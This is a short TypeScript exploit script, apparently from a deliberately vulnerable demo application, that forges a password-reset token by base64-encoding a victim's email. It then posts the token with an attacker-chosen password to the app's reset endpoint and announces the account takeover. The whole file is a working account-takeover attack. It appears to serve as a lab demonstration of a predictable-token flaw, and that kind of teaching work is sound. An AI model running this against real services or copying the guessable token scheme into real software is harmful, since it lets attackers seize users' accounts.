// Reset-token forgery. Demonstrates VULN #9.
// Token = base64(email). Mint locally, take over any account.
const BASE = process.env.BASE_URL ?? "http://localhost:3000";
const victim = process.argv[2] ?? "admin@demo.local";
const newPassword = process.argv[3] ?? "pwned123";

const token = Buffer.from(victim).toString("base64");
console.log(`[reset] forged token for ${victim}: ${token}`);

async function main() {
  const r = await fetch(`${BASE}/api/reset`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ token, newPassword }),
  });
  const body: any = await r.json();
  console.log(body);
  if (!r.ok || !body.ok) {
    console.log(`reset rejected (status ${r.status}). exploit failed.`);
    process.exit(1);
  }
  console.log(`now log in with new password: ${newPassword}`);
}

main();
